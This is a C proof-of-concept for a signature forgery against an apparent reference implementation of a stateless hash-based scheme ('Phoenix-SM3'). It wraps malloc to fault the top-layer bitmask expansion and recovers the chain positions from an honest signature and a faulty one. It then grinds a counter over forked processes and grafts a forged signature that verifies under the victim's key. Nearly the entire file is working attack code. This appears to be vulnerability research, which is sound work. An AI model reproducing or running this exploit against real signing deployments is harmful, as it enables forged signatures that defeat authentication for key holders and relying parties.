/* sign-19-12: grafting forgery from one signature made while the top-layer GWOTS+C
   bitmask expansion fails in the reference Phoenix-SM3 trees.  mgf1_sm3 drops the
   pseudoXOF status (sm3_drng.c:227-231), so merkle_sign keeps a stale bitmask
   (merkle.c:28,50), grinds the counter against it and signs genuine chain values
   at positions the verifier does not derive.  Build with the reference sources
   except sign.c and gwots.c, which are included for their static helpers, and with
   -Wl,--wrap=malloc,--wrap=thash_init_bitmask.

   usage: graft SAMPLES scan|NPROC   sample SAMPLES messages; "scan" stops there,
   otherwise graft from the sample with the cheapest counter search, run on NPROC
   processes. */
#include "sign.c"
#include "gwots.c"
#include <stdio.h>
#include <math.h>
#include <signal.h>
#include <unistd.h>
#include <sys/wait.h>
#include "drng.h"

DRNG_ctx drng_algorithm;
void *__real_malloc(size_t);
void __real_thash_init_bitmask(unsigned char *, unsigned int, const spx_ctx *, uint32_t[8]);
static int armed, nbm, fail_next, fired;
void *__wrap_malloc(size_t n)
{
    if (fail_next) { fail_next = 0; fired++; return NULL; }
    return __real_malloc(n);
}
/* While signing, fail the first allocation (the input copy, auxfunc.c:486-491) of the
   pseudoXOF call behind the top layer's bitmask expansion. */
void __wrap_thash_init_bitmask(unsigned char *o, unsigned int b, const spx_ctx *c, uint32_t a[8])
{
    if (armed && nbm++ == SPX_D - 1) fail_next = 1;
    __real_thash_init_bitmask(o, b, c, a);
    fail_next = 0;
}

/* Run verification up to the top layer: the message the top GWOTS signs, the top
   key-pair index, the layer-15 key-pair index, and the offset of the top layer. */
static void top_info(const uint8_t *sig, const uint8_t *m, size_t mlen, const uint8_t *pk,
                     unsigned char *msg_out, uint32_t *kp_out, uint32_t *kp15_out, size_t *off_out)
{
    spx_ctx ctx;
    unsigned char mhash[SPX_TFORS_MSG_BYTES], gwots_pk[SPX_GWOTS_BYTES];
    unsigned char root[SPX_TFORS_PK_BYTES], leaf[SPX_N], *mtmp;
    uint64_t tree; uint32_t idx_leaf, i;
    uint32_t indices[SPX_TFORS_K];
    uint32_t gwots_addr[8] = {0}, tree_addr[8] = {0}, gwots_pk_addr[8] = {0};
    const uint8_t *s0 = sig;
    size_t tfors_siglen;
    memcpy(ctx.pub_seed, pk, SPX_N);
    initialize_hash_function(&ctx);
    set_type(gwots_addr, SPX_ADDR_TYPE_GWOTS);
    set_type(tree_addr, SPX_ADDR_TYPE_HASHTREE);
    set_type(gwots_pk_addr, SPX_ADDR_TYPE_GWOTSPK);
    mtmp = alloc_message_buffer(m, mlen);
    ull_to_bytes(mtmp + mlen, COUNTER_SIZE, get_fors_counter(sig));
    hash_message(mhash, &tree, &idx_leaf, sig, pk, mtmp, mlen + COUNTER_SIZE, &ctx);
    free(mtmp);
    sig += SPX_N + COUNTER_SIZE;
    tfors_siglen = (size_t)bytes_to_ull(sig, 2);
    sig += 2;
    message_to_indices(indices, mhash, &ctx);
    set_tree_addr(gwots_addr, tree);
    set_keypair_addr(gwots_addr, idx_leaf);
    tfors_pk_from_sig(root, sig, mhash, &ctx, gwots_addr);
    sig += tfors_siglen;
    for (i = 0; i < SPX_D - 1; i++) {
        set_layer_addr(tree_addr, i);
        set_tree_addr(tree_addr, tree);
        copy_subtree_addr(gwots_addr, tree_addr);
        set_keypair_addr(gwots_addr, idx_leaf);
        copy_keypair_addr(gwots_pk_addr, gwots_addr);
        gwots_pk_from_sig(gwots_pk, sig, root, &ctx, gwots_addr, get_gwots_counter(sig));
        sig += SPX_GWOTS_BYTES;
        thash(leaf, gwots_pk, SPX_GWOTS_LEN, &ctx, gwots_pk_addr);
        compute_root(root, leaf, idx_leaf, 0, sig, SPX_TREE_HEIGHT, &ctx, tree_addr);
        sig += SPX_TREE_HEIGHT * SPX_N + COUNTER_SIZE;
        *kp15_out = idx_leaf;
        idx_leaf = (tree & ((1 << SPX_TREE_HEIGHT) - 1));
        tree = tree >> SPX_TREE_HEIGHT;
    }
    memcpy(msg_out, root, SPX_N);
    *kp_out = idx_leaf;
    *off_out = (size_t)(sig - s0);
}

/* The GWOTS+C bitmask of key pair kp in (layer, tree); bm[SPX_N] marks it as set. */
static void bitmask_of(unsigned char *bm, uint32_t layer, uint64_t tree, uint32_t kp, const spx_ctx *ctx)
{
    uint32_t a[8] = {0};
    set_layer_addr(a, layer);
    set_tree_addr(a, tree);
    set_keypair_addr(a, kp);
    set_type(a, SPX_ADDR_TYPE_COMPRESS_GWOTS);
    __real_thash_init_bitmask(bm, 1, ctx, a);
    bm[SPX_N] = 1;
}

/* GWOTS+C encoding of msg under counter ctr for top-layer key pair kp, with bitmask bm
   (computed for that key pair unless already set). */
static int encode_at(unsigned int *len, const unsigned char *msg, uint32_t kp, uint32_t ctr,
                     const spx_ctx *ctx, unsigned char *bm)
{
    uint32_t a[8] = {0};
    unsigned char digest[SPX_N];
    int csum;
    if (bm[SPX_N] != 1) bitmask_of(bm, SPX_D - 1, 0, kp, ctx);
    set_layer_addr(a, SPX_D - 1);
    set_tree_addr(a, 0);
    set_keypair_addr(a, kp);
    set_type(a, SPX_ADDR_TYPE_COMPRESS_GWOTS);
    ull_to_bytes(((unsigned char *)a) + SPX_OFFSET_COUNTER, COUNTER_SIZE, ctr);
    thash_fin(digest, msg, 1, ctx, a, bm);
    memset(len, 0, SPX_GWOTS_LEN * sizeof *len);
    csum = chain_lengths(len, digest);
    if (csum < GWOTS_SUM_BASE || csum > GWOTS_SUM_BASE + GWOTS_SUM_RANGE) return -1;
    len[SPX_GWOTS_LEN1] = (unsigned int)(csum - GWOTS_SUM_BASE);
    return 0;
}

static uint32_t width(uint32_t i)
{
    return i < SPX_GWOTS_W1_LEN ? SPX_GWOTS_W1 : i < SPX_GWOTS_LEN1 ? SPX_GWOTS_W2 : SPX_GWOTS_CHECKSUM_W;
}

/* Positions of the faulty signature's top chains, found by hashing against the honest
   one: no knowledge of the stale bitmask is used. */
static int recover(unsigned int *b, const unsigned char *sA, const unsigned int *a,
                   const unsigned char *sB, uint32_t kp, const spx_ctx *ctx)
{
    uint32_t ad[8] = {0}, i, s, w;
    unsigned char t[SPX_N];
    set_layer_addr(ad, SPX_D - 1);
    set_tree_addr(ad, 0);
    set_keypair_addr(ad, kp);
    set_type(ad, SPX_ADDR_TYPE_GWOTS);
    for (i = 0; i < SPX_GWOTS_LEN; i++) {
        const unsigned char *x = sA + i * SPX_N, *y = sB + i * SPX_N;
        w = width(i);
        set_chain_addr(ad, i);
        if (!memcmp(x, y, SPX_N)) { b[i] = a[i]; continue; }
        for (s = a[i] + 1; s < w; s++) {
            gen_chain(t, x, a[i], s - a[i], ctx, ad, w);
            if (!memcmp(t, y, SPX_N)) break;
        }
        if (s < w) { b[i] = s; continue; }
        for (s = 0; s < a[i]; s++) {
            gen_chain(t, y, s, a[i] - s, ctx, ad, w);
            if (!memcmp(t, x, SPX_N)) break;
        }
        if (s == a[i]) return -1;
        b[i] = s;
    }
    return 0;
}

/* log2 of P[random encoding dominates min(a, b) and its checksum offset is >= min offset]. */
static double graft_log2p(const unsigned int *a, const unsigned int *b)
{
    static double d[2][SPX_GWOTS_LEN * 64 + 1];
    int cur = 0, maxc = 0, c;
    uint32_t i, x, w, mi;
    double s = 0;
    memset(d, 0, sizeof d);
    d[0][0] = 1.0;
    for (i = 0; i < SPX_GWOTS_LEN1; i++) {
        w = width(i); mi = a[i] < b[i] ? a[i] : b[i];
        memset(d[cur ^ 1], 0, sizeof d[0]);
        for (c = 0; c <= maxc; c++)
            if (d[cur][c] != 0)
                for (x = mi; x < w; x++) d[cur ^ 1][c + (int)(w - 1 - x)] += d[cur][c] / w;
        maxc += (int)w - 1; cur ^= 1;
    }
    mi = a[SPX_GWOTS_LEN1] < b[SPX_GWOTS_LEN1] ? a[SPX_GWOTS_LEN1] : b[SPX_GWOTS_LEN1];
    for (c = GWOTS_SUM_BASE + (int)mi; c <= GWOTS_SUM_BASE + GWOTS_SUM_RANGE && c <= maxc; c++) s += d[cur][c];
    return s > 0 ? log2(s) : -999;
}

/* Counter search over [1, bound) split across nproc processes: the first counter whose
   encoding of msg dominates lo[] componentwise, or 0. */
static uint32_t grind(const unsigned char *msg, uint32_t kp, const unsigned int *lo, uint32_t bound,
                      const spx_ctx *ctx, int nproc)
{
    int fd[2], p;
    pid_t pids[256];
    uint32_t ctr = 0;
    if (nproc < 1) nproc = 1;
    if (nproc > 256) nproc = 256;
    if (pipe(fd)) return 0;
    for (p = 0; p < nproc; p++) {
        pids[p] = fork();
        if (pids[p] == 0) {
            unsigned char bm[SPX_N + 1] = {0};
            unsigned int f[SPX_GWOTS_LEN];
            uint32_t c, i;
            close(fd[0]);
            for (c = 1 + (uint32_t)p; c < bound; c += (uint32_t)nproc) {
                if (encode_at(f, msg, kp, c, ctx, bm)) continue;
                for (i = 0; i < SPX_GWOTS_LEN && f[i] >= lo[i]; i++) ;
                if (i == SPX_GWOTS_LEN) { if (write(fd[1], &c, sizeof c) != sizeof c) _exit(2); _exit(0); }
            }
            _exit(1);
        }
    }
    close(fd[1]);
    if (read(fd[0], &ctr, sizeof ctr) != sizeof ctr) ctr = 0;
    close(fd[0]);
    for (p = 0; p < nproc; p++) if (pids[p] > 0) kill(pids[p], SIGKILL);
    for (p = 0; p < nproc; p++) if (pids[p] > 0) waitpid(pids[p], NULL, 0);
    return ctr;
}

static int cmpd(const void *x, const void *y)
{
    double a = *(const double *)x, b = *(const double *)y;
    return (a > b) - (a < b);
}

int main(int argc, char **argv)
{
    unsigned char seed[64], msg[40];
    unsigned char pk[SPX_PK_BYTES], sk[SPX_SK_BYTES], skA[SPX_SK_BYTES];
    static unsigned char sA[SPX_BYTES + 64], sB[SPX_BYTES + 64], sF[SPX_BYTES + 64];
    static unsigned char bA[SPX_BYTES + 64], bB[SPX_BYTES + 64];
    static double lps[100000];
    unsigned char rA[SPX_N], rB[SPX_N], rF[SPX_N], fmsg[40], bm[SPX_N + 1];
    unsigned int aA[SPX_GWOTS_LEN], aB[SPX_GWOTS_LEN], aF[SPX_GWOTS_LEN], a15[SPX_GWOTS_LEN];
    unsigned int baA[SPX_GWOTS_LEN], baB[SPX_GWOTS_LEN], lo[SPX_GWOTS_LEN];
    size_t lA, lB, lF, tf, oA, oB, oF, i, blA = 0, boA = 0, boB = 0;
    uint32_t kA, kB, kF, k15, k15B, cA, cB, ctr, bkA = 0;
    long samples = argc > 1 ? atol(argv[1]) : 24, j, ok_s = 0, stale15 = 0, tries, signs = 0, best = -1;
    int scan = argc > 2 && !strcmp(argv[2], "scan");
    int nproc = argc > 2 && !scan ? atoi(argv[2]) : 1;
    spx_ctx ctx;
    DRNG_ctx saved;
    double bestp = -1e9;
    unsigned long long trials = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (samples < 1 || samples > 100000) return 2;
    for (i = 0; i < 64; i++) seed[i] = (unsigned char)(5 * i + 11);
    init_random_number(&drng_algorithm, seed, 64);
    crypto_sign_keypair(pk, sk);
    memcpy(ctx.pub_seed, pk, SPX_N);
    initialize_hash_function(&ctx);

    /* 1. Each sample: an honest signature, then the same signing call with the top-layer
       bitmask expansion failing. */
    for (j = 0; j < samples; j++) {
        int rs, v0, v1;
        snprintf((char *)msg, sizeof msg, "message signed by the victim %ld", j);
        saved = drng_algorithm;
        rs = crypto_sign_signature(sA, &lA, &tf, msg, strlen((char *)msg), sk);
        v0 = crypto_sign_verify(sA, lA, msg, strlen((char *)msg), pk);
        drng_algorithm = saved;
        armed = 1; nbm = 0; fired = 0;
        rs |= crypto_sign_signature(sB, &lB, &tf, msg, strlen((char *)msg), sk);
        armed = 0;
        v1 = crypto_sign_verify(sB, lB, msg, strlen((char *)msg), pk);
        if (rs || v0 || fired != 1 || v1 == 0) {
            printf("sample %ld: sign rc=%d, honest verify=%d, %d failures fired, faulty verify=%d\n", j, rs, v0, fired, v1);
            return 1;
        }
        top_info(sA, msg, strlen((char *)msg), pk, rA, &kA, &k15, &oA);
        top_info(sB, msg, strlen((char *)msg), pk, rB, &kB, &k15B, &oB);
        cA = get_gwots_counter(sA + oA); cB = get_gwots_counter(sB + oB);
        memset(bm, 0, sizeof bm);
        if (kA != kB || memcmp(rA, rB, SPX_N) || encode_at(aA, rA, kA, cA, &ctx, bm) ||
            recover(aB, sA + oA, aA, sB + oB, kA, &ctx)) {
            printf("sample %ld: top-layer positions not recovered\n", j);
            return 1;
        }
        /* Is the stale bitmask the layer-15 one, left on the stack by the previous merkle_sign? */
        bitmask_of(bm, SPX_D - 2, kA, k15, &ctx);
        if (!encode_at(a15, rA, kA, cB, &ctx, bm) && !memcmp(a15, aB, sizeof aB)) stale15++;
        lps[ok_s++] = graft_log2p(aA, aB);
        if (lps[ok_s - 1] > bestp) {
            bestp = lps[ok_s - 1]; best = j; bkA = kA; blA = lA; boA = oA; boB = oB;
            memcpy(bA, sA, sizeof bA); memcpy(bB, sB, sizeof bB);
            memcpy(baA, aA, sizeof aA); memcpy(baB, aB, sizeof aB);
        }
    }
    qsort(lps, (size_t)ok_s, sizeof lps[0], cmpd);
    printf("%ld signatures with the top-layer bitmask expansion failing: every one returned 0 and does not verify;"
           " top-layer chain positions recovered from an honest signature in %ld; stale bitmask equal to the layer-15 one in %ld\n",
           samples, ok_s, stale15);
    printf("per-trial grafting success: median 2^%.1f, best 2^%.1f (sample %ld)\n", lps[ok_s / 2], bestp, best);
    if (scan) return 0;

    /* 2. Attacker: own SK.seed below the top layer; sign own messages until one uses top key bkA. */
    memcpy(skA, sk, SPX_SK_BYTES);
    for (i = 0; i < 2 * SPX_N; i++) skA[i] ^= 0xa5;
    for (i = 0; i < SPX_GWOTS_LEN; i++) lo[i] = baA[i] < baB[i] ? baA[i] : baB[i];
    memset(bm, 0, sizeof bm);
    for (tries = 0; ; tries++) {
        snprintf((char *)fmsg, sizeof fmsg, "forged message %ld", tries);
        crypto_sign_signature(sF, &lF, &tf, fmsg, strlen((char *)fmsg), skA);
        signs++;
        top_info(sF, fmsg, strlen((char *)fmsg), pk, rF, &kF, &k15, &oF);
        if (kF != bkA) continue;
        /* 3. Counter search: the encoding must dominate the minimum of the two observed ones. */
        ctr = grind(rF, kF, lo, 1u << 31, &ctx, nproc);
        trials += ctr ? ctr : 1u << 31;
        if (ctr) break;
    }
    encode_at(aF, rF, kF, ctr, &ctx, bm);
    printf("attacker signed %ld own messages to hit top key %u; counter %u found after about %llu counter trials\n",
           signs, bkA, ctr, trials);
    printf("attacker's own signature before grafting: verify=%d\n",
           crypto_sign_verify(sF, lF, fmsg, strlen((char *)fmsg), pk));

    /* 4. Forge the top GWOTS signature from the lower of the two chain values. */
    {
        uint32_t a[8] = {0};
        unsigned char *dst = sF + oF;
        set_layer_addr(a, SPX_D - 1);
        set_tree_addr(a, 0);
        set_keypair_addr(a, kF);
        set_type(a, SPX_ADDR_TYPE_GWOTS);
        for (i = 0; i < SPX_GWOTS_LEN; i++) {
            const unsigned char *src = baA[i] <= baB[i] ? bA + boA : bB + boB;
            unsigned int from = baA[i] <= baB[i] ? baA[i] : baB[i];
            set_chain_addr(a, (uint32_t)i);
            gen_chain(dst + i * SPX_N, src + i * SPX_N, from, aF[i] - from, &ctx, a, width((uint32_t)i));
        }
        memcpy(dst + SPX_GWOTS_BYTES, bA + boA + SPX_GWOTS_BYTES, SPX_TREE_HEIGHT * SPX_N);
        save_gwots_counter(ctr, dst);
    }
    snprintf((char *)msg, sizeof msg, "message signed by the victim %ld", best);
    printf("forged signature on \"%s\": verify=%d; same signature on the victim's message: verify=%d\n",
           (char *)fmsg, crypto_sign_verify(sF, lF, fmsg, strlen((char *)fmsg), pk),
           crypto_sign_verify(sF, lF, msg, strlen((char *)msg), pk));
    (void)blA;
    return 0;
}
